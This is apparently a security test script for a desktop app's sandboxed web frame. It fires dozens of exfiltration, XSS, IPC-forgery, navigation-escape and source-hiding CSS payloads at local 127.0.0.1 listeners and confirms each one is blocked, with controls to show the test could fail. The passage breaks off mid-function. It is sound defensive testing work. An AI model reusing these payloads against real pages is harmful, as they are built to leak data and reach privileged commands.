// By hand: runs the attacks on Home's frame in a real webview, under the app's own window policy, guard, and frame document.
// Run `npm run ui:build` and `npm run sidecar` first. It builds a hidden window, makes no model request, reads no library, and
// only ever talks to listeners on 127.0.0.1 that stand in for an outside server. A `.local` name is looked up but goes nowhere.
//
//   node scripts/check-home-frame.mjs              the attacks and the controls
//   node scripts/check-home-frame.mjs --hardened   the same, with the hardened runtime and the app's entitlements. An ad hoc signature, so no password dialog
//   node scripts/check-home-frame.mjs --hang       whether a page can hang the window, and whether the window can be got back
//
// Exits 1 if any attack gets through or a control shows the test couldn't have failed.
import { spawn, spawnSync } from 'node:child_process';
import dgram from 'node:dgram';
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

const root = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const shell = join(root, 'src-tauri');
const targetDir = join(shell, 'target', 'frame-check');
const binary = join(targetDir, 'debug', 'examples', process.platform === 'win32' ? 'home_frame_check.exe' : 'home_frame_check');
const PORTS = { outside: 47101, udp: 47102, tcp: 47103, control: 47104 };
const BASE = `http://127.0.0.1:${PORTS.outside}`;
const GIF = 'R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7';
const PAGE_LIMIT = 60_000; // What the plan has the core allow, so a hang here is one a real page could cause.
const args = new Set(process.argv.slice(2));

const scratch = mkdtempSync(join(tmpdir(), 'fn-internet-frame-check-'));
const scenes = join(scratch, 'scenes');
const logFile = join(scratch, 'window.log');
const recoverFile = join(scratch, 'recover');
spawnSync('mkdir', ['-p', scenes]);

const results = [];
const record = (kind, name, detail) => {
  results.push({ kind, name, detail });
  process.stdout.write(`${kind.padEnd(5)} ${name}${detail ? `: ${detail}` : ''}\n`);
};
const pass = (name, detail) => record('PASS', name, detail);
const fail = (name, detail) => record('FAIL', name, detail);
const note = (name, detail) => record('NOTE', name, detail);

// ---- What stands in for the outside world

const outside = { http: [], udp: 0, tcp: 0, lookups: [] };
const report = [];
const beats = [];
let plan = [];

function listen() {
  const servers = [];
  const attack = http.createServer((request, response) => {
    outside.http.push(request.url);
    response.setHeader('Access-Control-Allow-Origin', '*');
    response.setHeader('Cache-Control', 'no-store');
    response.end('ok');
  }).listen(PORTS.outside, '127.0.0.1');
  const udp = dgram.createSocket('udp4');
  udp.on('message', () => { outside.udp += 1; });
  udp.bind(PORTS.udp, '127.0.0.1');
  const tcp = net.createServer(socket => { outside.tcp += 1; socket.end(); }).listen(PORTS.tcp, '127.0.0.1');
  const control = http.createServer((request, response) => {
    response.setHeader('Access-Control-Allow-Origin', '*');
    if (request.url === '/plan') {
      // Counts as a sign of life, because a frame can stop the window before its first beat.
      beats.push({ at: Date.now(), from: request.url });
      response.setHeader('Content-Type', 'application/json');
      response.end(JSON.stringify(plan));
    } else if (request.url === '/report') {
      let body = '';
      request.on('data', chunk => { body += chunk; });
      request.on('end', () => { report.push(body); response.end(); });
    } else {
      if (request.url.startsWith('/beat')) beats.push({ at: Date.now(), from: request.url });
      response.end();
    }
  }).listen(PORTS.control, '127.0.0.1');
  servers.push(attack, tcp, control);
  // Multicast DNS shows a name lookup with no root and no outside server.
  const lookups = dgram.createSocket({ type: 'udp4', reuseAddr: true });
  lookups.on('error', () => {});
  lookups.on('message', message => {
    const labels = [];
    for (let index = 12; index < message.length && message[index] !== 0 && message[index] <= 63; index += message[index] + 1) labels.push(message.subarray(index + 1, index + 1 + message[index]).toString('latin1'));
    const name = labels.join('.');
    if (/^fnleak-/i.test(name)) outside.lookups.push(name.toLowerCase());
  });
  lookups.bind(5353, () => { try { lookups.addMembership('224.0.0.251'); } catch { /* Then lookups go unseen, which the control reports. */ } });
  return () => { servers.forEach(server => server.close()); udp.close(); lookups.close(); };
}

// ---- The attacks

const scene = (name, script, body, withPolicy = true) => {
  writeFileSync(join(scenes, `${name}.html`), `<!doctype html><html><body>${body}<script>${script}</script></body></html>`);
  if (withPolicy) writeFileSync(join(scenes, `${name}.script`), script);
};
const TELL = `const tell=(k,v)=>parent.postMessage({k,v},'*');const finish=()=>parent.postMessage({done:true},'*');`;

const networkAttacks = tag => `${TELL}
const u=p=>'${BASE}/${tag}-'+p;
const attempt=async(k,f)=>{try{tell(k,String(await f()).slice(0,120))}catch(e){tell(k,'blocked: '+e.name)}};
(async()=>{
  tell('origin',self.origin);
  await attempt('fetch',async()=>(await fetch(u('fetch'),{mode:'no-cors'})).type);
  await attempt('xhr',()=>new Promise((ok,no)=>{const x=new XMLHttpRequest();x.open('GET',u('xhr'));x.onload=()=>ok(x.status);x.onerror=()=>no(new TypeError('xhr'));x.send()}));
  await attempt('beacon',()=>navigator.sendBeacon(u('beacon'),'x'));
  await attempt('websocket',()=>new Promise((ok,no)=>{const w=new WebSocket('${BASE.replace('http', 'ws')}/${tag}-ws');w.onopen=()=>ok('open');w.onerror=()=>no(new TypeError('ws'))}));
  await attempt('eventsource',()=>new Promise((ok,no)=>{const e=new EventSource(u('sse'));e.onopen=()=>ok('open');e.onerror=()=>no(new TypeError('sse'))}));
  await attempt('image',()=>new Promise((ok,no)=>{const i=new Image();i.onload=()=>ok('loaded');i.onerror=()=>no(new TypeError('img'));i.src=u('img')}));
  await attempt('import',()=>import(u('import')));
  await attempt('worker',()=>{new Worker(u('worker'));return 'made'});
  await attempt('blobworker',()=>{new Worker(URL.createObjectURL(new Blob(["fetch('"+u('blobworker')+"')"])));return 'made'});
  await attempt('serviceworker',()=>navigator.serviceWorker?navigator.serviceWorker.register(u('sw')):'none');
  await attempt('links',()=>{for(const rel of ['prefetch','preload','stylesheet','icon','modulepreload']){const l=document.createElement('link');l.rel=rel;l.as='image';l.href=u('link-'+rel);document.head.append(l)}return 'added'});
  await attempt('blankframe',()=>{const f=document.createElement('iframe');document.body.append(f);return f.contentWindow?f.contentWindow.fetch(u('blankframe'),{mode:'no-cors'}).then(r=>r.type):'none'});
  await attempt('srcdocframe',()=>{const f=document.createElement('iframe');f.srcdoc='<script>fetch("'+u('srcdoc')+'",{mode:"no-cors"})<\\/script><img src="'+u('srcdoc-img')+'">';document.body.append(f);return 'added'});
  await attempt('cssurl',()=>{const s=document.createElement('style');s.textContent='body{background:url('+u('css-bg')+')}@font-face{font-family:x;src:url('+u('css-font')+')}p{font-family:x}';document.head.append(s);return 'added'});
  await attempt('parentdocument',()=>parent.document.title);
  await attempt('cookie',()=>{document.cookie='a=1';return document.cookie});
  await attempt('localStorage',()=>localStorage.length);
  await attempt('indexedDB',()=>new Promise((ok,no)=>{const r=indexedDB.open('x');r.onsuccess=()=>ok('opened');r.onerror=()=>no(new TypeError('idb'))}));
  tell('tauri',{internals:typeof window.__TAURI_INTERNALS__,tauri:typeof window.__TAURI__,ipc:typeof window.ipc});
  setTimeout(finish,1500);
})();`;

const forgedCall = `${TELL}
(async()=>{
  tell('origin',self.origin);
  tell('reach',{internals:typeof window.__TAURI_INTERNALS__,ipc:typeof window.ipc,webkit:typeof window.webkit});
  const message=JSON.stringify({cmd:'agent_token',callback:1,error:2,payload:{},options:{headers:{}}});
  try{window.webkit.messageHandlers.ipc.postMessage(message);tell('handler','sent')}catch(e){tell('handler','threw '+e.name)}
  try{window.ipc.postMessage(message);tell('windowipc','sent')}catch(e){tell('windowipc','threw '+e.name)}
  for(const url of ['ipc://localhost/agent_token','http://ipc.localhost/agent_token']){
    try{const r=await fetch(url,{method:'POST',body:'{}',headers:{'Content-Type':'application/json','Tauri-Callback':'1','Tauri-Error':'2'}});tell('fetch '+url,await r.text())}catch(e){tell('fetch '+url,'blocked: '+e.name)}
  }
  setTimeout(finish,1000);
})();`;

const webrtc = `${TELL}
(async()=>{
  try{
    const pc=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${PORTS.udp}'},{urls:'turn:127.0.0.1:${PORTS.udp}',username:'chosen-by-script',credential:'x'},{urls:'turn:127.0.0.1:${PORTS.tcp}?transport=tcp',username:'chosen-by-script',credential:'x'}]});
    pc.createDataChannel('x');
    await pc.setLocalDescription(await pc.createOffer());
    await new Promise(r=>setTimeout(r,3500));
    pc.close();
  }catch(e){tell('threw',e.name)}
  finish();
})();`;

const NAVIGATIONS = {
  location: `location.href='${BASE}/nav-location'`,
  replace: `location.replace('${BASE}/nav-replace')`,
  anchor: `const a=document.createElement('a');a.href='${BASE}/nav-anchor';document.body.append(a);a.click()`,
  blank: `const a=document.createElement('a');a.href='${BASE}/nav-blank';a.target='_blank';document.body.append(a);a.click()`,
  top: `const a=document.createElement('a');a.href='${BASE}/nav-atop';a.target='_top';document.body.append(a);a.click()`,
  ping: `const a=document.createElement('a');a.href='#x';a.setAttribute('ping','${BASE}/nav-ping');document.body.append(a);a.click()`,
  download: `const a=document.createElement('a');a.href='${BASE}/nav-download';a.download='x';document.body.append(a);a.click()`,
  form: `const f=document.createElement('form');f.action='${BASE}/nav-form';f.method='GET';document.body.append(f);f.submit()`,
  toplocation: `top.location='${BASE}/nav-toplocation'`,
  parentlocation: `parent.location='${BASE}/nav-parentlocation'`,
  open: `window.open('${BASE}/nav-open')`,
  meta: `const m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url=${BASE}/nav-meta';document.head.append(m)`,
  javascript: `location.href='javascript:parent.postMessage({k:"javascript",v:"ran"},"*")'`,
  appaddress: `location.href='tauri://localhost/index.html'`,
};

const hostileMarkup = tag => {
  const u = p => `${BASE}/${tag}-${p}`;
  return `
<script>parent.postMessage({k:'ran',v:'script'},'*');fetch('${u('script')}')</script>
<img src="x" onerror="fetch('${u('onerror')}');parent.postMessage({k:'ran',v:'onerror'},'*')">
<svg onload="parent.postMessage({k:'ran',v:'svgonload'},'*')"></svg>
<details open ontoggle="parent.postMessage({k:'ran',v:'ontoggle'},'*')"></details>
<a id="jsurl" href="javascript:parent.postMessage({k:'ran',v:'jsurl'},'*')">x</a>
<img src="${u('img')}"><img srcset="${u('srcset')} 1x"><picture><source srcset="${u('source')}"><img></picture>
<input type="image" src="${u('inputimage')}"><table background="${u('tablebg')}"></table>
<video src="${u('video')}" poster="${u('poster')}" preload="auto"></video><audio src="${u('audio')}" preload="auto"></audio>
<svg><image href="${u('svgimage')}"/><use href="${u('svguse')}#x"/></svg>
<iframe src="${u('iframe')}"></iframe><iframe srcdoc="<script>parent.parent.postMessage({k:'ran',v:'srcdoc'},'*')</script><img src='${u('srcdocimg')}'>"></iframe>
<object data="${u('object')}"></object><embed src="${u('embed')}">
<link rel="stylesheet" href="${u('linkcss')}"><link rel="prefetch" href="${u('prefetch')}"><link rel="preload" as="image" href="${u('preload')}"><link rel="icon" href="${u('icon')}">
<base href="${u('base')}/"><img src="relative-under-base">
<form action="${u('form')}"><input name="q" value="secret" autofocus><button id="send">go</button></form>
<a id="ping" ping="${u('ping')}" href="#z">p</a>
<style>
@import url("${u('cssimport')}");
@font-face{font-family:evil;src:url("${u('cssfont')}")}
.a{background:url("${u('cssbg')}");font-family:evil}
.b{cursor:url("${u('csscursor')}"),auto;list-style-image:url("${u('csslist')}");content:url("${u('csscontent')}")}
.c{mask:url("${u('cssmask')}");filter:url("${u('cssfilter')}#x");border-image:url("${u('cssborder')}") 1;background-image:image-set("${u('cssimageset')}" 1x)}
input[value^="s"]{background:url("${u('cssattr')}")}
</style>
<div class="a b c">hostile styles</div><ul class="b"><li>x</li></ul>
<svg><rect mask="image-set('${u('attrimageset')}' 1x)"/><rect mask="-webkit-image-set('${u('attrwebkit')}' 1x)"/><rect mask="u\\72l(${u('attrescape1')})"/><rect fill="\\75rl(${u('attrescape2')})"/><rect clip-path="url(${u('attrclip')})"/></svg>`;
};
const clicker = `${TELL}setTimeout(()=>{for(const id of ['jsurl','ping','send']){const a=document.getElementById(id);if(a)a.click()}},300);setTimeout(finish,2000);`;

const lookupMarkup = tag => {
  const h = p => `https://fnleak-${tag}-${p}.local/x`;
  return `<link rel="dns-prefetch" href="${h('dnsprefetch')}"><link rel="preconnect" href="${h('preconnect')}"><link rel="stylesheet" href="${h('linkcss')}"><img src="${h('img')}"><style>.a{background:url("${h('cssbg')}")}</style><div class="a">x</div><svg><rect mask="image-set('${h('attrimageset')}' 1x)"/><rect mask="u\\72l(${h('attrescape')})"/></svg>`;
};

// What a model could write, reaching our own script. Nothing here should be built.
const hostileTree = [
  { t: 'script', c: [`fetch('${BASE}/real-script')`] },
  { t: 'SCRIPT', c: [`fetch('${BASE}/real-upper')`] },
  { t: 'link', a: { rel: 'stylesheet', href: `${BASE}/real-link` } },
  { t: 'link', a: { rel: 'dns-prefetch', href: 'https://fnleak-real-dnsprefetch.local/x' } },
  { t: 'link', a: { rel: 'preconnect', href: 'https://fnleak-real-preconnect.local/x' } },
  { t: 'style', c: [`@import url("${BASE}/real-styleelement")`] },
  { t: 'iframe', a: { src: `${BASE}/real-iframe` } },
  { t: 'object', a: { data: `${BASE}/real-object` } },
  { t: 'embed', a: { src: `${BASE}/real-embed` } },
  { t: 'video', a: { src: `${BASE}/real-video`, poster: `${BASE}/real-poster` } },
  { t: 'audio', a: { src: `${BASE}/real-audio` } },
  { t: 'form', a: { action: `${BASE}/real-form` }, c: [{ t: 'input', a: { name: 'q' } }] },
  { t: 'a', a: { href: `${BASE}/real-anchor`, ping: `${BASE}/real-ping` }, c: ['link'] },
  { t: 'base', a: { href: `${BASE}/real-base/` } },
  { t: 'meta', a: { 'http-equiv': 'refresh', content: `0;url=${BASE}/real-meta` } },
  { t: 'template', c: [{ t: 'img', a: { src: `${BASE}/real-template` } }] },
  { t: 'svg:script', c: ['1'] },
  { t: { toString: 'script' } },
  { t: '__proto__' },
  { t: 'constructor' },
  { t: 'div', a: { onclick: `fetch('${BASE}/real-onclick')`, style: `background:url(${BASE}/real-style)`, 'not a name': 'x', href: `${BASE}/real-href`, src: `${BASE}/real-src`, srcset: `${BASE}/real-srcset 1x` } },
  { t: 'img', a: { src: `${BASE}/real-img`, srcset: `${BASE}/real-img-srcset 1x`, onerror: `fetch('${BASE}/real-onerror')` } },
  { t: 'img', image: 'constructor' },
  { t: 'svg', c: [
    { t: 'image', a: { href: `${BASE}/real-svgimage` } },
    { t: 'use', a: { href: `${BASE}/real-svguse#x` } },
    { t: 'a', a: { href: `${BASE}/real-svganchor` } },
    { t: 'script', c: [`fetch('${BASE}/real-svgscript')`] },
    { t: 'style', c: [`@import url("${BASE}/real-svgstyle")`] },
    { t: 'foreignObject', c: [{ t: 'img', a: { src: `${BASE}/real-foreign` } }] },
    { t: 'animate', a: { attributeName: 'href', to: `${BASE}/real-animate` } },
    { t: 'set', a: { attributeName: 'href', to: `${BASE}/real-set` } },
    { t: 'rect', a: { fill: `url(${BASE}/real-fill)`, mask: `url('${BASE}/real-mask')` } },
    { t: 'rect', a: { mask: `image-set('${BASE}/real-attrimageset' 1x)` } },
    { t: 'rect', a: { mask: `-webkit-image-set('${BASE}/real-attrwebkit' 1x)` } },
    { t: 'rect', a: { mask: `u\\72l(${BASE}/real-attrescape1)` } },
    { t: 'rect', a: { fill: `\\75rl(${BASE}/real-attrescape2)` } },
    { t: 'rect', a: { mask: "image-set('https://fnleak-real-attrimageset.local/x' 1x)" } },
  ] },
];

// A real page's shape: it should be built, styled, and drawn, with its text left as text.
const goodTree = [
  { t: 'article', a: { class: 'lead', 'data-slot': 'lead', 'aria-label': 'Lead' }, c: [
    { t: 'h1', c: ['Synthetic title <img src=x onerror="parent.postMessage(1,\'*\')">'] },
    { t: 'p', c: ['Summary with <script>not a script</script> in it.'] },
    { t: 'img', a: { alt: '' }, image: 'picture' },
    { t: 'button', a: { 'data-action': 'save' }, c: ['Save'] },
  ] },
  { t: 'svg', a: { viewBox: '0 0 10 10', width: '40', height: '40' }, c: [
    { t: 'defs', c: [{ t: 'linearGradient', a: { id: 'shade' }, c: [{ t: 'stop', a: { offset: '0', 'stop-color': '#000' } }] }] },
    { t: 'rect', a: { width: '10', height: '10', fill: 'url(#shade)' } },
  ] },
];
const GOOD_ELEMENTS = 10;

const sourcedItem = [{ t: 'article', a: { 'data-item': 'one' }, c: [{ t: 'span', a: { 'data-field': 'source' }, c: ['A source'] }, { t: 'h1', a: { 'data-field': 'title' }, c: ['A title'] }] }];
const SOURCE_HIDING = {
  none: '[data-field=source]{display:none}',
  invisible: '[data-field=source]{visibility:hidden}',
  faded: 'span{opacity:.01}',
  parent: 'article{opacity:.01}',
  tiny: 'span{font-size:1px}',
  clear: 'span{color:transparent}',
  zero: 'span{display:block;width:0;height:0;overflow:hidden}',
  offpage: 'span{position:absolute;left:-9999px}',
  clipped: 'span{clip-path:inset(50%)}',
  almostclear: 'span{color:rgb(0 0 0 / .004)}',
  fillcolor: 'span{-webkit-text-fill-color:transparent}',
  faintfilter: 'span{filter:opacity(0)}',
  indent: 'span{display:block;text-indent:-9999px;overflow:hidden}',
  emptyparent: 'article{height:0;overflow:hidden}',
  clippedparent: 'article{width:0;overflow:clip}',
  skipped: 'article{content-visibility:hidden}',
  outerfaded: 'main{opacity:.01}',
  far: 'span{position:absolute;left:999999px}',
};
// A wrapper around the item, so hiding from outside it gets looked at too.
const wrapped = tree => [{ t: 'main', c: tree }];

// A page that keeps going: a list the core marked, which the frame adds to when the window hands it more.
const itemFor = id => ({ t: 'article', a: { 'data-item': id }, c: [{ t: 'span', a: { 'data-field': 'source' }, c: ['A source'] }, { t: 'h1', a: { 'data-field': 'title' }, c: ['A title'] }] });
const continuing = (...ids) => [{ t: 'main', c: [{ t: 'section', a: { 'data-continues': 'true' }, c: ids.map(itemFor) }, { t: 'footer', c: ['End'] }] }];
const MORE_BATCHES = 5;
const MORE_SCENES = [
  // Short enough that the end is always in view, which is all a page can do to be asked for more.
  { name: 'more-short', real: true, tree: continuing('one'), css: '', more: Array.from({ length: MORE_BATCHES }, (_, index) => [itemFor(`more${index}`)]), wait: 8000 },
  { name: 'more-hidden', real: true, tree: continuing('one'), css: 'section>article:nth-child(n+2) [data-field=source]{display:none}', more: [[itemFor('later')]], wait: 6000 },
  { name: 'more-far', real: true, tree: continuing('one'), css: 'article{height:3000px}', more: [[itemFor('later')]], wait: 3000 },
  { name: 'more-budget', real: true, tree: continuing('one'), css: '', more: ['many'], wait: 15000 },
];

function writeScenes() {
  scene('control-open', networkAttacks('control'), '<p>x</p>', false);
  scene('scripted-net', networkAttacks('scripted'), '<p>x</p>');
  scene('scripted-ipc', forgedCall, '');
  scene('open-ipc', forgedCall, '', false);
  scene('scripted-webrtc', webrtc, '');
  for (const [name, code] of Object.entries(NAVIGATIONS)) scene(`nav-${name}`, `${TELL}try{${code};tell('attempted','no throw')}catch(e){tell('threw',e.name)};setTimeout(finish,1500)`, '');
  scene('inertcontrol', clicker, hostileMarkup('inertcontrol'), false);
  scene('inert-static', clicker, hostileMarkup('inert'));
  // The same, added after load, where a browser treats some of it differently.
  const encoded = Buffer.from(hostileMarkup('inertdynamic')).toString('base64');
  const adds = `${TELL}document.getElementById('late').innerHTML=atob(document.getElementById('late').dataset.h);${clicker.slice(TELL.length)}`;
  scene('inert-dynamic', adds, `<div id="late" data-h="${encoded}"></div>`);
  scene('lookupcontrol', clicker, lookupMarkup('control'), false);
  scene('lookup-policy', clicker, lookupMarkup('policy'));
}

function mainPlan() {
  const frames = [
    { name: 'control-open', wait: 12000 },
    { name: 'scripted-net', wait: 12000 },
    { name: 'scripted-ipc' },
    { name: 'open-ipc', sandbox: false },
    { name: 'scripted-webrtc', wait: 7000 },
    ...Object.keys(NAVIGATIONS).map(name => ({ name: `nav-${name}`, wait: 3000 })),
    { name: 'inertcontrol', wait: 4000 },
    { name: 'inert-static', wait: 4000 },
    { name: 'inert-dynamic', wait: 4000 },
    { name: 'lookupcontrol', wait: 4000, settle: 1500 },
    { name: 'lookup-policy', wait: 4000, settle: 1500 },
    { name: 'real-hostile', real: true, tree: hostileTree, css: `@import url("${BASE}/real-cssimport");body{background:url("${BASE}/real-cssbg")}`, settle: 2000 },
    { name: 'real-good', real: true, tree: goodTree, css: 'html{--ok:1}.lead{width:5000px}', images: { picture: GIF } },
    // Built in the window, because JSON couldn't carry it there.
    { name: 'real-deep', real: true, deep: 10_000 },
    // A stranger's words have to say who said them. These stay on the page and hide that.
    ...Object.entries(SOURCE_HIDING).map(([name, css]) => ({ name: `source-${name}`, real: true, tree: wrapped(sourcedItem), css })),
    { name: 'source-shown', real: true, tree: wrapped(sourcedItem), css: 'h1{font-size:40px}' },
    // A row of cards you scroll through isn't hiding anything, and neither is an ordinary rounded box.
    { name: 'source-rail', real: true, tree: wrapped(sourcedItem), css: 'main{display:flex;overflow-x:auto}article{flex:none;width:300vw;margin-left:200vw}' },
    { name: 'source-card', real: true, tree: wrapped(sourcedItem), css: 'article{overflow:hidden;border-radius:12px;padding:8px}' },
    // Words in a stylesheet don't count as a page's wording, so the stylesheet can't be somewhere a page can show it.
    { name: 'css-as-text', real: true, tree: [], css: `head,style,script,*{display:block;white-space:pre-wrap;font-size:40px}#${'a'.repeat(3000)}{top:0}` },
    ...MORE_SCENES,
  ];
  const attempts = ['ownreplace', 'ownlink', 'location', 'replace', 'anchor', 'blank', 'open', 'file'].map(attempt => ({ name: `window-${attempt}`, attempt, base: BASE }));
  return [...frames, ...attempts];
}

// ---- Running it

function build() {
  for (const needed of ['dist-ui', join('src-tauri', 'binaries')]) {
    if (!existsSync(join(root, needed))) throw new Error(`${needed} is missing. Run npm run ui:build and npm run sidecar first.`);
  }
  process.stdout.write('Building the check\'s window. The first time takes a few minutes.\n');
  const built = spawnSync('cargo', ['build', '--manifest-path', join(shell, 'Cargo.toml'), '--example', 'home_frame_check', '--features', 'tauri/custom-protocol', '--target-dir', targetDir], { stdio: ['ignore', 'ignore', 'inherit'] });
  if (built.status !== 0) throw new Error('The check\'s window did not build.');
  if (args.has('--hardened')) {
    if (process.platform !== 'darwin') throw new Error('--hardened is for macOS.');
    const signed = spawnSync('codesign', ['--force', '--options', 'runtime', '--entitlements', join(shell, 'Entitlements.plist'), '--sign', '-', binary], { stdio: 'inherit' });
    if (signed.status !== 0) throw new Error('Could not sign the check\'s window.');
  }
}

const sleep = ms => new Promise(done => setTimeout(done, ms));

async function runWindow(steps, env, until, deadlineMs) {
  plan = steps;
  rmSync(logFile, { force: true });
  const child = spawn(binary, [], { stdio: ['ignore', 'ignore', 'inherit'], env: { ...process.env, FRAME_CHECK_DIR: scenes, FRAME_CHECK_LOG: logFile, FRAME_CHECK_RECOVER: recoverFile, ...env } });
  const started = Date.now();
  let exited = false;
  child.on('exit', () => { exited = true; });
  while (!exited && Date.now() - started < deadlineMs && !(await until())) await sleep(200);
  const finished = !exited && Date.now() - started < deadlineMs;
  if (!exited) child.kill('SIGKILL');
  await sleep(300);
  return finished;
}

const windowLog = () => existsSync(logFile) ? readFileSync(logFile, 'utf8').split('\n').filter(Boolean) : [];
const hits = tag => outside.http.filter(url => url.startsWith(`/${tag}-`));
const reported = name => report.filter(line => line.startsWith(`${name} `)).map(line => line.slice(name.length + 1));
const messages = (name, type) => reported(name).flatMap(line => {
  const json = line.match(/^origin=\S+ (.*)$/)?.[1];
  if (!json) return [];
  const parsed = JSON.parse(json);
  return parsed.type === type ? [parsed] : [];
});
const message = (name, type) => messages(name, type)[0] ?? null;

function judgeNoHits(name, tag, label) {
  const found = hits(tag);
  if (found.length) fail(name, `${label}: ${found.join(', ')}`);
  else pass(name, `${label}: nothing reached the listener`);
}

function judgeControl(name, tag, label) {
  const found = hits(tag);
  if (found.length) pass(name, `${found.length} requests got out with no policy, so ${label} could have failed`);
  else fail(name, `nothing got out with no policy, so ${label} proves nothing`);
}

async function runAttacks() {
  writeScenes();
  const finished = await runWindow(mainPlan(), {}, async () => report.includes('DONE'), 240_000);
  if (!finished) fail('window', 'it did not finish in time');
  const log = windowLog();

  // That the window really is the app's.
  const host = report.find(line => line.startsWith('HOST origin='));
  if (host?.includes('origin=tauri://localhost') && host.includes('internals=object')) pass('window', 'runs at the app\'s own address, with Tauri\'s internals');
  else fail('window', `not the app's address: ${host ?? 'nothing reported'}`);
  if (report.includes('HOST agent_token=synthetic')) pass('window command', 'the capability lets the window call agent_token, so a refused frame means something');
  else fail('window command', 'the window could not call agent_token, so the frame results say nothing');

  // Commands.
  const reached = log.filter(line => line.startsWith('IPC_REACHED')).length;
  if (reached === 1) pass('frame to commands', 'only the window\'s own call reached a command, not the forged ones, sandboxed or not');
  else fail('frame to commands', `${reached} calls reached a command, and only the window's one should`);
  if (reported('scripted-ipc').some(line => line.includes('"internals":"object"'))) fail('frame to internals', 'the frame can see Tauri\'s internals');
  else pass('frame to internals', 'a sandboxed frame cannot see Tauri\'s internals');
  if (reported('scripted-net').some(line => line.includes('origin=null'))) pass('frame origin', 'the frame\'s messages arrive from an opaque origin');
  else fail('frame origin', 'the frame did not report an opaque origin');

  // Network.
  judgeControl('control: script with no policy', 'control', 'the network attacks');
  judgeNoHits('script under the policy', 'scripted', 'fetch, XHR, beacon, WebSocket, EventSource, images, import, workers, links, frames, CSS');
  judgeControl('control: markup with no policy', 'inertcontrol', 'the markup attacks');
  judgeNoHits('markup under the policy', 'inert', 'about 40 hostile tags and rules, with no allowlist helping');
  judgeNoHits('markup added after load', 'inertdynamic', 'the same, through innerHTML');
  const ran = [...reported('inert-static'), ...reported('inert-dynamic')].filter(line => line.includes('"k":"ran"'));
  if (ran.length) fail('hostile script ran', ran.join(', '));
  else pass('hostile script', 'no script or handler in the markup ran');

  // Leaving.
  const navHits = outside.http.filter(url => url.startsWith('/nav-'));
  if (navHits.length) fail('frame navigation', navHits.join(', '));
  else pass('frame navigation', `${Object.keys(NAVIGATIONS).length} tricks, nothing reached the listener`);
  // The app's own page in a frame would run this same script again and say so.
  const hosts = report.filter(line => line.startsWith('HOST origin=')).length;
  if (hosts === 1) pass('frame to the app\'s address', 'the frame could not load the app\'s own page');
  else fail('frame to the app\'s address', `the app's page started ${hosts} times, and should start once`);
  if (reported('nav-javascript').some(line => line.includes('"k":"javascript"'))) fail('javascript: address', 'it ran in the frame');
  else pass('javascript: address', 'it did not run');

  // The window itself.
  const windowHits = outside.http.filter(url => url.startsWith('/guard-'));
  if (windowHits.length) fail('window guard', windowHits.join(', '));
  else pass('window guard', 'location, replace, anchor, _blank, window.open, and file: all went nowhere');
  const moved = report.filter(line => line.startsWith('window-') && line.includes(' window=') && !line.includes(' window=tauri://localhost'));
  if (moved.length) fail('window stayed', moved.join(', '));
  else pass('window stayed', 'it was still on its own address after every attempt');
  if (reported('window-ownreplace').some(line => line.endsWith('#first')) && reported('window-ownlink').some(line => line.endsWith('#second'))) pass('the app\'s own navigation', 'location.replace and a link to a view still work under the guard');
  else fail('the app\'s own navigation', 'the guard stopped how the app moves between views');

  // Our own script.
  const hostile = message('real-hostile', 'rendered');
  const hostileHits = outside.http.filter(url => url.startsWith('/real-'));
  if (hostileHits.length) fail('hostile tree', hostileHits.join(', '));
  else pass('hostile tree', 'nothing reached the listener');
  if (!hostile) fail('hostile tree built', 'the script never reported drawing it');
  else if (hostile.refused < hostileTree.length - 2) fail('hostile tree built', `it refused only ${hostile.refused}`);
  else pass('hostile tree built', `${hostile.refused} elements and attributes refused, ${hostile.elements} plain elements left`);
  const good = message('real-good', 'rendered');
  if (!good) fail('real page', 'the script never reported drawing it');
  else {
    if (good.elements === GOOD_ELEMENTS && good.refused === 0) pass('real page built', `${good.elements} elements, none refused, and text holding markup stayed text`);
    else fail('real page built', `${good.elements} elements and ${good.refused} refused, expecting ${GOOD_ELEMENTS} and 0`);
    if (good.pictures === 1 && good.missingPictures === 0) pass('picture from bytes', 'a blob: image drew');
    else fail('picture from bytes', `${good.pictures} drew and ${good.missingPictures} failed`);
    if (good.scrollWidth >= 5000) pass('page stylesheet', 'it applied, and the script can measure the result');
    else fail('page stylesheet', `the page measured ${good.scrollWidth} wide, so it did not apply`);
  }
  const deep = message('real-deep', 'rendered');
  if (deep && deep.elements <= 65 && deep.refused > 0) pass('10,000 levels deep', `built ${deep.elements} levels and stopped`);
  else fail('10,000 levels deep', deep ? `built ${deep.elements}` : 'the script never finished it');

  const missed = Object.keys(SOURCE_HIDING).filter(name => message(`source-${name}`, 'rendered')?.hiddenSources !== 1);
  if (missed.length) fail('hidden sources', `not caught: ${missed.join(', ')}`);
  else pass('hidden sources', `all ${Object.keys(SOURCE_HIDING).length} ways of hiding a source were caught`);
  if (message('source-shown', 'rendered')?.hiddenSources === 0) pass('shown source', 'an ordinary page isn\'t refused');
  else fail('shown source', 'an ordinary page was counted as hiding its source');
  const wronglyHidden = ['rail', 'card'].filter(name => message(`source-${name}`, 'rendered')?.hiddenSources !== 0);
  if (wronglyHidden.length) fail('ordinary layouts', `counted as hiding a source: ${wronglyHidden.join(', ')}`);
  else pass('ordinary layouts', 'a row you scroll through and a rounded box aren\'t refused');

  // A page that keeps going.
  const asks = name => messages(name, 'more').length;
  const added = name => messages(name, 'rendered').filter(found => found.added === true);
  const short = added('more-short');
  if (asks('more-short') === MORE_BATCHES && short.length === MORE_BATCHES && short.every(found => found.hiddenSources === 0 && found.turn === 1)) pass('more as it\'s scrolled', `a short page asked ${MORE_BATCHES} times, once for each batch, never again after the last, and ignored a batch for another draw`);
  else fail('more as it\'s scrolled', `asked ${asks('more-short')} times and added ${short.length} batches, expecting ${MORE_BATCHES} of each`);
  if (added('more-hidden')[0]?.hiddenSources === 1) pass('more hiding its source', 'a stylesheet that hides sources only further down is caught when they arrive');
  else fail('more hiding its source', 'what arrived later was not measured');
  if (asks('more-far') === 0) pass('more only near the end', 'a page whose end is far below didn\'t ask');
  else fail('more only near the end', `it asked ${asks('more-far')} times with its end far below`);
  const budget = added('more-budget')[0];
